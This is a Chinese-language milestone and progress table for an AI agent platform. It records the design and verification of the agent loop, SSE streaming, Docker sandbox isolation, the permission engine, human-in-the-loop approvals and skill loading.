| T4.4 | `agent/loop.py`（纯函数式 + 依赖注入）：turn 循环、`max_turns`、错误分类、`RunStatus` 迁移、事件产出、`run.config_version` 落库 | ScriptedModelClient 驱动：单轮/多轮/超轮/模型错误 四条用例。**清偿两处 `TODO(T4.4)` **：状态机定稿为 **6 态、无 `cancelling`**（取消 = `cancel_requested` 位），`0001_init.sql` 的 CHECK **就地收紧**（首次部署前、库内无数据；重建表配方在 `migrate.py` 的事务契约下会触发子表 CASCADE，故不走新迁移）+ 结构守卫用例钉两侧相等；`ModelTurn.is_empty` ⇒ `failed/empty_response`（不重发：SDK 已重试过传输，重发只是烧钱）。细节见 progress-history.md | ✅ |
| T4.5 | `agent/runner.py`：RunManager（进程内 task 监督、`cancel_requested`、崩溃→`RUN_FAILED`、重启回收悬挂 run） | 集成：启动→cancel→终态正确；模拟重启后悬挂 run 被标记 | ✅ |

### M5 SSE 运行时 + 前端骨架（端到端聊天）

| ID | TODO | 验证 | 状态 |
|---|---|---|---|
| T5.1 | `agent/sse.py`：EventHub（thread 级 fan-out）、SSE 编码、心跳、`Last-Event-ID` 重放、慢客户端丢弃策略（不阻塞 run）。**落地形态**：hub 传**唤醒**而非事件（帧一律从 `event_log` 读，live ⊆ durable 成结构事实；于是“丢弃策略”不存在 per-client 队列可丢，写者物理上无法等待读者）；`RunRecorder` = `loop.EventSink`（delta 批量、shape 事件即时 flush）；`Event` 信封落 `agent/events.py`（§4）；编码层给 `id:`/`event:`/`data:` + `retry:` + `: ping` + `SSE_HEADERS`（HTTP 路由仍归 T5.2）。**接手 T4.5 的两条**：① EventHub 顶上 `RunEventBus` 接缝并**删除 `EventLogBus`**（`main.py` 改接；`start()`/`reclaim_dangling()` 的终态事件从此既落库又推给在线订阅者）；② reducer 规则 —— **终态 run 事件若没有配对的 `message.completed`，那个气泡按 `aborted` 收尾**：按开工前确认**仍归 reducer**（T5.4 `web/lib/reduce.ts` 是实现处），本层交付它的前提（两条路径顺序一致、终态帧恰送达一次）并以测试内参考 fold 钉死 | 集成：断线→重连→无缺失（对比 `event_log`）；**supervisor-only 终态**（模型前的接线错、崩溃、开机回收）在重放与 live 两路上都能闭合气泡 | ✅ |
| T5.2 | API：`/threads`、`/threads/{id}/messages`(202+run_id)、`/threads/{id}/stream`、`/runs/{id}(/events)`、`/runs/{id}/cancel`、`client_msg_id` 幂等。**入口装配部分（`app/main.py` lifespan + 服务构建 + session/CSRF 中间件 + 已完成的 `/auth/*`、`/capabilities`、`/healthz` 挂上）已于 2026-11-26 提前落地**（让服务能起、能调既有 API）。**剩余部分 2026-11-29 起拆三片做（用户选定：每片做完停下等确认）**：**a 装配层** `app/agent/assembly.py`（`ProviderClients` 代际引用计数 + `RunAssembler.submit` 的四步顺序，见 §4）；**b REST 路由** `api/threads.py`/`api/messages.py`/`api/runs.py`（`POST /threads`、`GET /threads(/{id})(/messages)`、`POST /messages`→202+run_id 幂等、`GET /runs/{id}`、`GET /runs/{id}/events?after_seq=&limit=`（run 局读属 T5.x，走 `EventLogRepo` 新增读法）、`POST /runs/{id}/cancel`）；**c stream 路由** `api/stream.py`（`GET /threads/{id}/stream`：`Last-Event-ID` 或 `?after=`、`?run_id=`、`SSE_HEADERS`/`SSE_MEDIA_TYPE`，包 `hub.stream(...)`）+ e2e | ✅ |
| T5.3 | TS 类型生成：`scripts/gen_typescript.py`（pydantic JSON Schema → json-schema-to-typescript）+ `make gen-ts` + 漂移即失败 | `make gen-ts && git diff --exit-code` | ✅ |
| T5.4 | `web/` 脚手架：Next.js(App Router)+TS+Tailwind、`lib/api.ts`(CSRF/session)、登录页、`lib/sse.ts` 自解帧、`lib/reduce.ts`(事件→UI state，按 `(run_id,seq)` 去重)、聊天面板流式渲染 | `npm run build`；reducer 有 vitest；浏览器登录+流式对话可用 | ✅ |
| T5.5 | thread 列表/切换/标题、markdown + 代码块渲染、错误态与重连提示；`/capabilities` 侧栏（我能调用哪些 tools/skills/agents + 是否需要审批；**不显示** config version、来源 hash、MCP 命令行 —— §7 的脱敏口径要在前端也成立，别自己拼出来）+ 注册页（`/auth/register`，开放注册） | 手动 + vitest 渲染用例；断言侧栏 DOM 里不含 `.yaml` 路径与 sha256 串 | ✅ |

### M6 工具系统 + Docker 沙箱

| ID | TODO | 验证 | 状态 |
|---|---|---|---|
| T6.1 | `tools/base.py`+`registry.py`：注册表**由 snapshot 构建**（内置工具 `enabled` 位 + timeout/大小按 `tools.yaml` 收紧，硬上限不可被配置突破）、args 校验、namespace 冲突检测 | 单测：禁用工具不进 catalog；超限配置被钳制并 warning；非法 schema 报错 | ✅ |
| T6.2 | `tools/dispatcher.py`：`concurrency_safe` 并行 + 写类串行、per-tool 超时、结果 spill/artifact、`tool_call` 行写入 | 单测：并行 safe 总耗时≈max；unsafe 串行；超时→TOOL_CALL_FAILED | ✅ |
| T6.3 | `sandbox/base.py` + `FakeSandbox` + `config sandbox` 限额消费 + 镜像 `sandbox/image/Dockerfile` + `make sandbox-build`。**默认 `network_mode: none`（D8）⇒ 镜像必须自带 agent 真会用的全部工具链**：coreutils/git/rg/jq/find/python3 + 一组常用包（requests/httpx、pandas? 由 §1.2 范围决定，宁缺勿滥、写清单进 `docs/sandbox.md`），因为运行期装不了任何东西；镜像内保留 `--index-url` 参数化以便将来开网络时复用。镜像版本与 `settings.sandbox.image_tag` 绑定，加依赖 = 改 Dockerfile + rebuild（配置级动作，非运行时）。**部署环境的出网能力差异很大**（公共 registry 与默认 PyPI 在不少环境不可达，需 registry mirror / 包索引代理）⇒ Dockerfile 里的 apt/pip 源与基础镜像 tag 都要可从 `settings.yaml`（`apt_mirror`/`pip_index_url`/`base_image`）注入并参数化覆盖；构建失败要给出"哪个源不可达"的清晰错误，不要只抛 docker 退出码 | FakeSandbox 单测；`@pytest.mark.docker`：build+exec 回显；**断网构建路径**：把 mirror URL 指向不可达主机时，构建报错能指名失败的源；**无网可用路径**：默认 `none` 档下，镜像自带的工具链必须能跑通全部内置工具（任何步骤依赖运行期联网都算缺陷） | ✅ |
| T6.4 | `sandbox/docker.py`：`ensure`(复用/创建：label、cap-drop、no-new-privileges、限额、tmpfs、非 root user、**`--network` 按 `settings.sandbox.network_mode` 取 `none`（**默认**，此时不创建任何网络）\| `internal` \| `per_user_bridge`**；后两档才建每用户一张自定义网络 `va-net-<user_hash>` 并与容器同生命周期创建/销毁)、`exec`(argv 直传、env allowlist、超时 kill)、`release`、lifespan `reconcile`(**孤儿容器 + 孤儿网络**清理 + idle TTL + `max_live_containers` 计数与 LRU)。**禁止使用默认 `bridge`**（同网段互通会打破跨用户隔离，ADR-005） | docker 测试：容器复用命中、超时 kill、跨用户**文件**不可见、重启对账同一容器；**网络三条硬断言**（设计前提，回归不许退化）：① 用户 B 容器连用户 A 容器 IP 不可达；② `network_mode: internal` 下容器出网失败；③ `none` 下连网关都连不到 | ✅ |
| T6.5 | `builtin/fs.py`：read_file(offset/limit/行号)、write_file、edit_file(str_replace 精确+唯一性)、delete/move（仅 workspace 内 + 默认 ask）；host 侧 realpath。**范围含 `list_dir`**（同为 host 侧 workspace 读，与 fs 共用一套接缝；glob/grep 仍在 T6.6）。写类四个工具实现已落地但缺省仍 `enabled: false`（T1.5 决策不变，开不开是运维动作） | 单测：diff 正确、str_replace 不唯一拒绝、越界拒绝、二进制/编码检测 | ✅ |
| T6.6 | `builtin/search.py`(glob/grep 沙箱内 fd/rg，输出限量) + `builtin/shell.py`(bash：默认 ask、cwd 持久、env 净化、硬超时)。**默认 `none` 档下必须把网络类失败翻译成人话**：捕获 `ENETUNREACH`/`EHOSTUNREACH`/`EAI_AGAIN`/DNS 解析失败，在 tool result 里明确"沙箱无网络（`network_mode: none`）；需要网络请改 `config/settings.yaml` 并 `kill -HUP <pid>`"，而不是把裸 traceback 丢给模型让它瞎猜下一步 | FakeSandbox argv 断言 + docker e2e：`git status` 类命令；**网络失败翻译用例**：默认档下容器内 `python -c "urllib.request.urlopen('https://example.com')"` → tool result 含上述指引且不含裸 traceback | ✅ |
| T6.7 | `builtin/net.py`：`http_fetch`（host 侧、SSRF 校验、**域名 allowlist 来自 `tools.yaml`**、大小/重定向/超时、HTML→文本粗提取）。注意这是 **host 侧**工具，其 allowlist 是沙箱网络放开后我们仅剩的应用层控制点；`settings.sandbox.network_mode=per_user_bridge` 时容器内 `curl` 不受此 allowlist 约束（只能靠 §8.4 的部署前提兜底），这个不对称要写进 `docs/`（不能让文档暗示"http_fetch 有 allowlist ⇒ 出网受控"） | 单测：私有地址/元数据 IP/非 http scheme/allowlist 外域名被拒；本地 fixture 正常抓取；docker e2e：容器内可直连白名单外主机（记录为**已知不对称**，非缺陷） | ✅ |
| T6.8 | loop 接入 tools：`TOOL_CALL_*` 事件（args 增量→完成→结果）、tool message 回灌、失败分类（`ToolOutcome.status`/`code` + `tool_call.*` 载荷类型化并进 `make gen-ts`）；装配注入 `BUILTIN_TOOL_SPECS`（`ToolRegistries` 每代一次）+ `ToolDispatcher` 每 run 一个 + `DockerSandbox` 生命周期（boot 探测/reconcile/housekeeping、reload 改限额）；`/capabilities` 改由 spec 派生（删 `TOOL_METADATA`）；`config-check` 加 registry 交叉核对；顺带定位并修掉 Q11（§13.2 第 11 条） | e2e：ScriptedModelClient 发一次 `read_file` → 前端出现工具卡片与结果 | ✅ |
| T6.9 | 前端对话呈现收敛（纯展示层，不动 service/SSE/类型生成）：新增 `web/src/lib/transcript.ts` 折叠"行 + bubble → 卡片"，① 一次工具调用合成一张卡（按 `tool_call.payload.id` ↔ `tool_result.payload.call_id` 配对，历史里独立的 `role='tool'` 行不再自成一行，角色词前置成 `tool: <name>  <state>`）；② **一次用户输入 = 一张卡**（按 `message.run_id` 合并同一 run 的多个 assistant/tool 行与在飞 bubble；user 行强制断卡 —— `assembly.py` 给 user 行也打了同一个 `run_id`），卡内 `process` 折叠区按时间序放每轮 thinking / 中间文本 / 工具行，主体只留最终回答；③ run 终局结论只在卡头出现一次（重取历史后不再丢失）。流式展开、结束后全成功收起、有失败保持展开 | 纯函数单测（配对、分组、去重、孤儿结果、live/history **深度等价**）+ markup 用例；`make web-test`、`npm run build` | ✅ |

### M7 权限引擎（读配置，不写配置）

| ID | TODO | 验证 | 状态 |
|---|---|---|---|
| T7.1 | `permissions/types.py` + `rules.py`：pattern grammar（`ToolName`、`ToolName(prefix*)`、`mcp__srv__*`）、匹配器、**deny > ask > allow**（效果优先，不看特异性） | 表驱动单测（通配、命名空间、无前缀全匹配、冲突效果） | ✅ |
| T7.2 | `permissions/modes.py`：`default/plan/acceptEdits/bypass` preset 与 tool 属性合成默认决策；`policy.disallow_bypass` 生效；plan 模式下写类工具强制 deny | 单测：mode × tool-kind 决策矩阵；disallow_bypass 时 snapshot 里的 bypass 请求被拒 | ✅ |
| T7.3 | `permissions/engine.py`：以 snapshot.rules 为唯一规则源；`PermissionResult` 带 `rule_source(file:line)` + `reason` + `suggested_rule_yaml`；结果写进 `tool_call`。**落地**：`suggested_rule_yaml` 字段随 T7.5 取消而移除（§13-D6），余下按原要求落地 | 集成：allow/ask/deny 三路径；用户隔离（同一规则对所有用户一致，跨 thread 不串） | ✅ |
| T7.4 | `permissions/grants.py`：进程内 `SessionGrantStore`（key = user+thread+pattern，TTL 默认 = 进程/快照存活期），命中即免询问；**不落库、不提供写规则端点**。**落地见 `progress-history.md` §2**：存活期实现为快照 `version` 进 key（无计时器、无 reload 钩子）；只降级 `ask`，deny/plan 地板不可翻越；`PermissionResult` 新增 `grant_pattern` | 单测：grant 后同类免问；重启/reload 后失效；无 HTTP 写路径（grep 端点清单） | ✅ |
| T7.5 | ~~`suggested_rule_yaml` 生成：把“我刚想允许 `bash(git *)`”渲染成可提交到 `config/permissions.yaml` 的片段（含 note 字段），仅作为文本回给前端~~ **取消（§13-D6）**：它预设了“用户要的是永久化的入口”，而用户侧没有改配置的权力，也不该被指向那里——那条动作住在产品外（文件 + `kill -HUP`）。且 T7.4 之后“该允许什么”已由 `grant_pattern` 结论化，生成器只剩 3 行 YAML 模板，而模板本身会把配置文件路径、schema 与 operator `note` 原文送进注册用户可见面与模型上下文（§7 判例） | ~~单测：生成片段可被 `loader` 解析回等价规则~~（grammar 可解析这半由 T7.4 的 `grantable_pattern`/`covers` 用例承担：生成即经 `parse_pattern`，拼不出就不 offer） | ➖ |
| T7.6 | **引擎文本去掉配置身份**（§13-D6 逼出的修复，T7.3-T7.5 期间在漏）：`_reason` 与 `_grant_reason` 不再内嵌 `file:line` / `file#index` 标签与配置文件名；**规则 `note` 与 pattern 保留**（解释通道），机制名保留（plan 地板 / bypass / 属性表 / 有条规则要求批准）。**落地**：句式改为“a configuration rule denies this call (pattern '…'; note: …)” / “session grant '…' answers this call's ask”；grant 句不再重复规则 pattern（仅当规则范围比记住的宽时补一句）；`PermissionResult.rule` → `GateDecision.rule_source` → DB 列的指针链不变（无端点读）。附带把出厂两条运维自述 note 改成对外文案 | 逐句式表驱动（8 形 × 正向 `expected` + 反向 `config/`、`permissions.yaml`、`:22`、`#0` 不得出现）；e2e 用**出厂配置**验 deny 与 ask 的 `tool_call.failed.preview`：含 pattern 与 note 子串、不含 `permissions.yaml`，而 `rule_source` 列仍是真 `file:line` | ✅ |

### M8 中断与 human-in-the-loop

| ID | TODO | 验证 | 状态 |
|---|---|---|---|
| T8.1 | `hitl/`：`interrupt` 表 + `raise_interrupt`（写库→`INTERRUPT_RAISED`→Future 等待）+ resolve（校验用户、幂等、唤醒）+ timeout→expired。**收窄 T4.5 的回收规则**：开机回收目前把三个 active 态一律落 `failed`（M4 没有 interrupt 表，无法区分"可恢复的等待"与"被抛弃的等待"）；本项起改为 **有 pending interrupt 的 `awaiting_input` 行保留**，其余照旧。**落地**（§4 草图更新）：表首写者 `InterruptRepo`（settle 全 CAS、输家采纳行、`expire_overdue` 为第二处 no-principal 写）+ `InterruptService`（状态位由 service 写、等待方自恢复；raise 两缝 rollback；cancel→shielded `cancelled`）；回收收窄做在 `reclaim_active` 的 SQL 里并返回 `(reclaimed, kept)`，`reclaim_dangling` 先 expire 后 sweep；事件载荷类型化进 gen-ts（expired/cancelled 借 resolved 事件的 `status`） | e2e：ask→resolve→循环恢复；重复 resolve 幂等；超时置 expired；**重启演练**：带 pending interrupt 的行开机后仍可 resolve，无 interrupt 的 `awaiting_input` 行被回收 | ✅ |
| T8.2 | 权限接入：`ask` → `type=permission` interrupt → once/session/拒绝；**session 授权只能落引擎为该 interrupt 记录的那条 `grant_pattern`（不接受客户端自带 pattern，否则一次点确认就能扩权），generation 取该 run 的 snapshot.version**；拒绝回灌为模型可读的错误（机制名 + 规则 `note` + `grant_pattern` 都可以给——那是“拦的是什么、记住的是什么”的解释；**不给 `rule_source`、不给配置文件名、不给 YAML**——§13-D6，T7.6 已收口引擎句式）；崩溃恢复（pending 重启后仍可 resolve） | e2e + 重启测试（进程重启后同一 interrupt 可 resolve，run 继续）。**落地**：ask 驻留做在 dispatcher（新增 `ApprovalChannel` 协议 + `Approval`；行的 `pending`→`mark_running` 之前 await，三出口 deny/expired/cancel 各自先行落终态行）；问题文本由引擎拥有（`GateDecision.ask: PermissionAsk`，`ask` 与 `effect=="ask"` 由 `__post_init__` 钉成互为充要）；`app/hitl/prompts.py` 定义 `type=permission` 的 prompt/answer 线形状并进 gen-ts，`app/hitl/permission.py` 是 grant 的唯一写入口（pattern 只读行、generation 在世取 `run.config_version`／续跑取当前代）；人等待时间经 `ToolOutcome.waited_ms` 从 run 墙钟里退还；跨重启：`latest_for_tool_call` 读回已答记录 + `RunAssembler.resume` 重建同一 run 行并真重放该调用 | 见 [progress-history.md](progress-history.md) §2 T8.2 | ✅ |
| T8.3 | `builtin/ask.py`：`ask_user`（1-4 问、选项、multiSelect、Other 自由文本）+ `type=question` 的 prompt/response 子 schema。**落地**：线形状 `QuestionPrompt`/`QuestionAnswer` 进 `hitl/prompts.py`（边界值住 `builtin/ask.py`，被 prompts 反向 import ⇒ schema 与行一份真相），策略住新 `hitl/questions.py`（run 侧三分支同 T8.2；答案侧全部约束读 server 行上的 prompt；**不 mint grant、不写 audit**），端点分发住新 `hitl/answers.py`（行决定处理器）。三处契约新增：`ToolSpec.self_bounded`（等人的截止由 `interrupt.timeout_at` 给，dispatcher 不套 per-call 超时——避免双钟赛跑把 run 行留在 `awaiting_input`）、`ToolContext.questions`/`tool_call_id`（照 `sandbox` 的结构化接缝先例）、`ToolFailure.hitl_unavailable`。等待的时间经 `ToolResult.metadata.waited_ms` → `ToolOutcome.waited_ms` 退还 run 墙钟（否则 1800s 的等待正好把 `wall_clock_s=1800` 的 run 判死）。**跨重启一起修**：`_resumable_calls` 除 `pending` 外还认领"工具声明 self_bounded 的行已 `running`"的调用（`bash` 由声明排除，重放副作用不可能），`ToolCallRepo.reassert_running` 提供不重写 `started_at` 的 `running`→`running` CAS。**开启**：`ask_user` 在同一次改动里从 `_unimplemented_entry` 翻成默认 enabled（`tools.yaml` 同步），`read_only: true`+kind=`interactive` 保证问题之上不再叠审批 | 单测：payload schema（`test_tools_ask_user.py` 走真 registry 断言派生 schema 与逐字节回灌文本）、答案回灌格式；通道双侧（`test_hitl_questions.py`，29 例）；e2e 含"重启后 running 行被认领且答案送到模型"与 parked 时 cancel（`test_api_hitl_e2e.py`）；守卫同步：roster 11 个、`self_bounded` 名单、mode 矩阵双向镜像、shipped config enabled 集、gen-ts 提交物 | ✅ |
| T8.4 | `enter_plan_mode`/`exit_plan_mode`：plan 审批 interrupt（含 plan 文本）+ 批准后 mode 切换（会话级，非配置）。**落地**：线形状 `PlanPrompt{tool,from_mode,modes,plan,reason}`/`PlanAnswer{decision,mode}` 进 `hitl/prompts.py`（边界常量住 `tools/builtin/plan.py`，被 prompts 反向 import ⇒ schema 与行一份真相；`decision` 复用 allow/deny 词表）；策略住新 `hitl/plans.py::PlanModes`（run 侧三分支同 T8.2/T8.3 + **采纳已答行时按行重落 effect**；答案侧校验 mode ∈ 行上候选集、行 CAS→effect→audit 的安全次序、`scope` 与客户端自带 mode 一律拒）；效果住新 `permissions/thread_modes.py::ThreadModeStore`（照 grants 姿态：内存、有界、代次键、prune-on-sight、不写库），读取一律经 `resolve_thread_mode`/`enforceable_mode`（**夹紧**：不在 `allowed_modes`、或是 `bypass`，一律回落行值并 drop+warn），写者唯一（守卫扫 `.set_mode(` 调用点 == `app/hitl/plans.py`，`app/api/**` 只读）；三读者同源：引擎 `_effective_mode(ctx)`（**一次解析喂五处**：`modes.decide`/`_reason`/`PermissionResult.mode`/`GateDecision.ask.mode`——原先卡面取出生 mode，切换后每张卡都会谎报 plan）、`ContextBuilder.mode_source`（每轮）、装配的出生 mode；提示词按 mode 缓存重渲染且**只有 permissions 段变**（时间戳钉在 run 出生刻），`params_json` 加 `permission_mode_live` + 稳定 note 码 `mode_switch_in_session`；新契约：`ToolContext.plans`、`PlanChannel{enter,request}`、`AuditAction.THREAD_MODE`（效果只在内存 ⇒ 痕迹在审计，同 `SESSION_GRANT` 的理由）；`enter` 免审但**必须**带 `reason`（它不写 interrupt 行，reason 是唯一留在 `args_json`/审计里的意图）；工具对「已是 plan / 不在 plan / 本部署不供该档 / 无可切目标」回 **ok 的状态答复**而非 error（`failed` 徽章会把状态说成故障）；`config-check` 新增 warning：对这两个工具写 `ask`/`deny` 规则会破坏流程（deny 焊死到重启、ask 一次决定两张卡） | e2e：plan→批准→写工具解禁；拒绝→留在 plan。**落地**：单测 `test_permissions_thread_modes.py`（store + 夹紧 + 写者守卫）、`test_tools_plan_mode.py`（声明/派生 schema/**无 mode 参数**/五支文本/`hitl_unavailable`/半接线 `ToolContractError`/`waited_ms` 退还/20ms 预算下 exit 活而 enter 死/AST 守卫）、`test_hitl_plans.py`（候选集、建行、批准·拒绝·超时·取消、重挂不二行、**采纳重落 effect 且审计只补一次**、`mode_unenforceable`/`mode_unrecorded`、400 家族、重放幂等、prompt 读不懂降级、跨用户 absent、`PlanPrompt` 的 §13-D6 字段守卫、生成物含两形状）；e2e 6 例（floor→批准→`ask` 且**提示词已改口**、拒绝→仍 floor、答案只能挑候选集、enter 免审但同 run 内即生效、重启后 `delivered=resumed` 且 effect 由行重落、`GET /threads/{id}` 的生效 mode）；守卫同步：roster 13、`self_bounded`={ask_user,exit_plan_mode}、mode 矩阵双向镜像、shipped config enabled 集、默认关闭名单 5→3、`CODE_PRODUCERS`、`AuditAction` 词表、gen-ts 提交物 | ✅ |
| T8.5 | 前端审批 UI：`ApprovalDialog`（工具/目标/diff 摘要/风险 + 规则 `note` + **once / session 两档**（附“本会话将记住 `bash(git *)`”一行，即 `grant_pattern`）+ 取消按钮）、待办角标、重连后恢复 pending。**卡片不含配置身份**：无 `rule_source`、无文件名、无 YAML、无“去改配置”提示，也不提供复制按钮（§13-D6：用户侧只有这三档结局，没有永久档，也没有指向运维面的替代方案） | 手动验证 + vitest（store 状态迁移）。**落地**（原话里的 `ApprovalDialog` 成形为**非模态贴底卡片**，理由同 T6.8 对 `SANDBOX_MODE` 的先例：等待期间用户要读的正是被遮住的上下文，故 `role="group"` 而非 `role="dialog"`）：纯层 `web/src/lib/interrupts.ts`（行的 `type` 决定读者、字段逐个 narrow 而非展开 ⇒ §13-D6 是结构性的：`rule_source`/文件名/行号/YAML 在 `CardView` 里没有能装下它的键；store 转移 `mergePage`/`beginResolve`/`resolveDelivered`/`resolveRejected`/`dismissCard`/`expireOverdue`；句子只有一个作者：`deliveredSentence`+`resumeReasonSentence`+`expiredSentence`+`classifyRejection`）；`web/src/lib/useInterrupts.ts`（队列读 + 触发：boot / SSE 帧 / 本 tab 答完 / tab 回到前台，**无轮询**——角标仍以 fetch 为准，事件只当触发器）；`web/src/components/ApprovalCard.tsx`（一个 tray 按 kind 分三种渲染 + 隐藏/结果/过期三条线）；`reduce.ts` 自此折叠 `interrupt.raised` 与 `interrupt.resolved`（只折"这个 run 停在谁身上"，卡片内容一律来自读，因为 boot 静默过期不发事件）；角标住 Sidebar 头部 + 线程行的 `last_run_id` 对账。**T8.2 留的决定据此收口**：卡片显示「整条调用」不加端点——`tool_call.args_delta` 的 JSON 文本已在 transcript 的折叠里，按"同名且仍 `streaming` 的那一次调用"配对，**歧义即不显示**（错配一个参数比少显示一段更坏）。**✕ 的语义 = 隐藏，不是回答**（行仍 pending、角标仍计数、tray 留一个可恢复的计数条）。§13-D6 的另一半做成断言：对抗 fixture 里塞满 `rule_source`/`suggested_rule_yaml`/绝对路径，渲染串里一个都不许出现 | ✅ |
| T8.6 | 运行中引导：`/threads/{id}/steer` + loop 在 turn 边界注入 + 前端输入不阻塞。**落地**：引导是一条 `message` 行（`role='user'`、`run_id=` 当时活跃的 run、text part payload `kind:'steer'`）⇒ 无新表/新列/迁移，跨重启天然被历史重放带走，`client_msg_id` 幂等共用 `idx_message_client_msg`；新 `app/agent/steering.py`（`SteerQueue`：`seq > watermark` 的**消费式**游标 + `steer_content` 走 `render_history` 同一渲染器 + 两个界：`STEERS_PER_BOUNDARY`/`MAX_QUEUED_STEERS`=8、`MAX_STEER_CHARS`=4000，越界是拒绝不是挤掉）；`LoopDeps.steers` 是第三个边界接缝（次序 cancel → wall clock → steers → build，`_inject_steers` 只 append 不写行）；**`repair_history` 的第 0 遍 `regroup_tool_answers`** 是本片真正的正确性关口：引导行能落在「开调用的 assistant 行」与「答调用的 tool 行」之间，行序不重排 ⇒ 该线程之后每个请求都被 provider 拒（且只在重启后暴露），重排后在世 context 与重放历史仍然逐字节相同；`RunAssembler.steer` 走 `submit` 那把 `_ThreadGate`（否则引导行可落在开局行**之下**，任何 watermark 都读不到）；parked 语义定死「允许，排在答案之后」，响应带 `run_status`；`submit` 的 409 `use_instead` 不再指向一个不存在的端点；词汇表首个新增事件值 `message.steered`（27，`MessageSteeredPayload{turn,message_ids,chars}` 进 gen-ts）+ 稳定 note 码 `steered_in_session`；前端：run 活着时 Enter 直接 `/steer`（`no_active_run` 回落成 `POST /messages`，即"它其实是一个新回合"），`send` 返回 `SendOutcome` 使失败不再清空草稿，`reduce.ts` 折 `steers: messageId→turn`（内容仍只来自行），`transcript.ts` 给注三态句子（queued / read at turn N / 本 run 未读到——下一 run 会在历史里读到），引导行仍按规则 3 断卡（合并进 run 卡会掩盖"run 是在被打断之后继续的"） | e2e：长 run 中追加指令被采纳。**验证**：见 [progress-history.md](progress-history.md) §2 T8.6 | ✅ |

### M9 Skills（文件即配置）

| ID | TODO | 验证 | 状态 |
|---|---|---|---|
| T9.1 | `skills/frontmatter.py`：解析/校验（name、description、when_to_use、allowed_tools、model、version），slug 规则、正文大小上限。**落地**：新 `app/skills/frontmatter.py`（`SkillDoc` + `split_frontmatter` / `read_frontmatter_file` / `parse_skill_file` / `scan_skills` / `is_skill_slug` + 两个界常量）。字段形状仍归 T1.1 的 `SkillFrontmatter`，本层只管"需要文件或目录树才答得出"的四件事：**栅栏**（改用 loader 的 `parse_yaml_document`，它与 `validate_model` 一起由私有转正 ⇒ 全仓只剩一个 YAML 阶段与一个"pydantic 错误→finding"的转换，frontmatter 自此也拒绝重复键，且报错行号按文件计）；**身份**（先判目录名是否为合法 slug——判据是 schema 的 `SlugStr` 而不是第二份正则——再判 `name` 等于它，顺序决定报错指不指得到人）；**两个界**（正文 16 KiB，按出厂 `max_result_bytes` 反推"T9.3 的 `skill_load` 永不截断一个合法 skill"；整文件 64 KiB 是**读界**，以 `read(N+1)` 实现而非 `stat`）；**跨根一 slug 一文档**（`scan_skills` 因此收多根，T9.2 传插件 skills 时冲突已有唯一作者；返回按 slug 排序 ⇒ 索引段的字节确定性）。`app/config/check.py` 的私有 `_frontmatter`/`_model_issues` 删除并改调本层，`agents/*.md` 共用同一个栅栏读取器（守卫钉住"栅栏只有一个作者"）。**失败的规则不产出行**：slug 是一行的键，所以坏 skill 同时从 `dump` 与 `GET /capabilities` 消失 | 单测：缺字段、非法 YAML、slug 冲突报 error。**验证**：见 [progress.md](progress.md) §2 T9.1 | ✅ |
| T9.2 | `SkillIndex` 进 snapshot：扫 `config/skills/` + `config/plugins/*/skills/`，内容 sha256 变更 → reload 后新 version 生效；thread 启动时读当前快照。**落地**：新 `app/skills/index.py`（`SkillEntry{doc, origin}` / `SkillIndex`（按 slug 排序 + 唯一，`__post_init__` 钉成结构）/ `scan_skill_index(config_dir, repo_root, plugins)`——只算 `enabled` 插件，ADR-011；根去重 ⇒ 声明 `path: config` 的插件不会把 operators 树扫两遍）。扫描发生在 `assemble_snapshot` **内部**（"这份快照有哪些技能"不允许被忘记），所以 `load_config` 改为把整个装配丢进 `to_thread`（§3 的 purity 说法随之改成"六份文档 + 资源树都在工作线程读"）。`SkillDoc` 随片带上 `content_sha256`（**整文件**字节，不是正文：被评审的单位是文件）与 `root`（出处是扫描的事实，不是路径形状猜出来的）。坏 SKILL.md 自此 **error ⇒ 拒启动、reload 保留旧快照且不消耗版本号**（与坏文档同一扇门；代价成文：今天只有 config-check 抱怨的事，明天会让服务起不来）。读面全部改接：`/capabilities` 与 `dump`/`report` 读 `snapshot.skills`（report 多三列 operator/`plugin:<name>`、sha256、`body_bytes`，正文本身不进 report），`config-check` 的引用完整性也读它 ⇒ 它不再有第二条扫 `config/skills` 的路；`check.scan_resources` 因此改名 `scan_agents`（只剩 agents，T10.1 收）。守卫钉住 `app/api`/`app/agent` 不得 import `app.skills.*`（运行时只许读快照） | 单测：改文件→reload→index 更新；未 reload 时旧快照不变（不撕裂）。**验证**：见 [progress.md](progress.md) §2 T9.2 | ✅ |
| T9.3 | progressive disclosure：system 只带索引（name/description/when_to_use）；`skill_load(name)` 返回正文 + 附属文件清单（只读、限 workspace/skill 目录）。**落地**：新 `app/tools/builtin/skill.py`（`skill_load(slug, resource?)`，kind=`read`+`read_only`+concurrency_safe，`permission_target` 返回 slug ⇒ 规则可写 `skill_load(pdf-notes)`）。① **正文取自 `ctx.snapshot.skills`**（`ToolContext.snapshot` 本就是 run 出生那代 ⇒ 不需要新接缝，改盘+reload 也不会改写一个在跑 run 被告知的事；用例直接钉），附属文件才读盘。② **边界复用 `app.workspace.paths.resolve_within`**（唯一的 realpath 包含性检查：absolute/空/NUL 拒、符号链接不跟随、分隔符边界感知），拒绝文案自己写（"workspace" 的字样对技能是错的）且不含 host 路径（§8.6）。③ **一次结果封顶 16 KiB**（正文界与附属界同为 `MAX_SKILL_BODY_BYTES`）⇒ 永不溢出成 artifact —— 溢出的话模型会被引导"用文件工具读"，而文件工具看不见 `config/`，那是一句兑现不了的承诺（与 T9.1 的界互相咬合）。④ **清单必须可操作**：`resource` 参数 + 清单里写出调用式样；深度 ≤4、条数 ≤100，截断要说出来而不是静默。⑤ **信任**：结果**不套** `<untrusted>`——豁免名单 `INSTRUCTION_RESULT_TOOLS` 住 `app/agent/context.py`（§8.5 契约的家）而**不是** `ToolSpec` 上的开关：一个能让自己的输出自证为指令的工具层，等于谁都能扩信任区。默认仍是包裹（未知名字、旧行、MCP/plugin 一律被包）；tag 中和照旧做（免包 ≠ 允许伪造别人的隔离区）；两侧（loop 的在世轮次与历史重渲染）共用同一个 `render_result` ⇒ 逐字节相同。**代价成文**：`enabled` 但未 `trusted` 的插件所贡献正文同样落在信任区内（ADR-011 的 Python 界线未动，但这条新界线要说清）。⑥ **不设每 run 加载次数上限**：上下文预算已有唯一作者（`max_turns`/`wall_clock_s`，压缩归 T13.2）。⑦ **开关与实现同一个改动**：`skill_load` 离开 `_unimplemented_entry`（`tools.yaml` 同步），连带 roster 14、默认关闭名单 2、`test_api_tools_e2e.py` 的"在册无实现"样本换成 `task` | e2e：先 load 再执行；system token 不随 skill 数量线性膨胀。**验证**：见 [progress.md](progress.md) §2 T9.3 | ✅ |
